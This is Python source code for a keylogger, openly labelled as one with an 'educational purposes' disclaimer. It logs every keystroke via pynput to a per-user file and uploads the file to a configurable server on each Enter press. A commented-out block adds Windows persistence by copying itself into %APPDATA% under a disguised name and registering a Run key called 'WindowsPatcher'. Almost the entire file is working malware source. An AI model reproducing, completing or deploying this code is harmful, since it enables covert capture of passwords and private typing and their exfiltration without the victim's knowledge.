import os, time, datetime, random#, shutil, sys, winreg
import getpass as x
import requests as reqs
from pynput import keyboard

""""
Important Notice:
This keylogger was developed solely for educational and training purposes.
Any use by third parties, especially for malicious or unauthorized activities, is completely beyond my control.
I do not take responsibility for any improper or illegal use of this software.
"""

#PERSISTANCE FAILED ATTEMPT :(
'''
def add_persistence(admin):
    name = "WindowsPatcher"
    path_to = os.path.realpath(sys.argv[0])

    #Copy to %APPDATA%\SystemLogs\
    destiny = os.path.join(os.getenv("APPDATA"), "SystemLogs")
    destiny_exe = os.path.join(destiny, "system.exe")
    
    #If it is already there, then there is no need to add it again
    if os.path.exists(destiny_exe):
        return

    os.makedirs(destiny, exist_ok=True)
    shutil.copyfile(path_to, destiny_exe)

    #Add register to run once the system boots
    #If user is admin
    if admin:
        try:
            _key = winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(_key, name, 0, winreg.REG_SZ, destiny_exe)
            winreg.CloseKey(_key)
        except PermissionError:
            add_persistence(admin=False)
    else:
        _key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(_key, name, 0, winreg.REG_SZ, destiny_exe)
        winreg.CloseKey(_key)
try:
    add_persistence(admin=True)
except Exception as e:
    time.sleep(60)
    try:
        add_persistence(1)
    except:
        pass
'''


########################
####PROGRAM SETTINGS####
########################

#The server receiving the logs
SERVER_URL = 'http://localhost:8080/logs'

#Time
now = datetime.datetime.now().strftime("%d-%m-%y at %H:%M:%S")

#The name of the files are: OS username + random alhphabet letter. This is to make sure that no files will conflict
alphabet_random_letter = ['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z']
random_letter_selector = alphabet_random_letter[random.randint(0,25)]
username = x.getuser()
path_to = os.path.join(os.path.dirname(__file__), 'logs')
filename = f'{path_to}/{username}{random_letter_selector}.txt'

#Must fist define the special keys that we want to keep track of
special_keys = {
    keyboard.Key.caps_lock,
    keyboard.Key.backspace,
    keyboard.Key.enter,
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.esc
}

def send_to_server():
    try:
        with open(f'{filename}', 'r') as reading:
            files = {
                'file': (os.path.basename(filename), reading)
                }
            response = reqs.post(SERVER_URL, files=files)
            response.raise_for_status()
                        
    except reqs.exceptions.ConnectionError as e:
        pass
    except reqs.exceptions.HTTPError as err:
        pass
    except Exception as e:
        pass
    return

#It first opens the document appending new content to it
#Each time the function is called it writes the pressed button 
def logger(key):
    with open(f'{filename}', 'a') as f:
        try:
            f.write('{}'.format(
                key.char))
        except AttributeError:
            if key == keyboard.Key.space:
                f.write('_')
            if key == keyboard.Key.enter:
                f.write('\n--- ENTER [{}] ---\n'.format(
                    now
                ))
                send_to_server()        
            elif key in special_keys:
                #In order to avoid the output being "Key.backspace" for example, I instead separate 'Key.' from the rest
                #and the output can normally be "backspace", "ctrl" for example
                obj_key = '{}'.format(key)
                splitted_key = obj_key.split('.')
                key_formatted = splitted_key[1]
                f.write('\n{} [{}]\n'.format(
                    key_formatted, now
                ))

#Starts the logger function for each pressed button
with keyboard.Listener(on_press=logger) as listener:
    listener.join()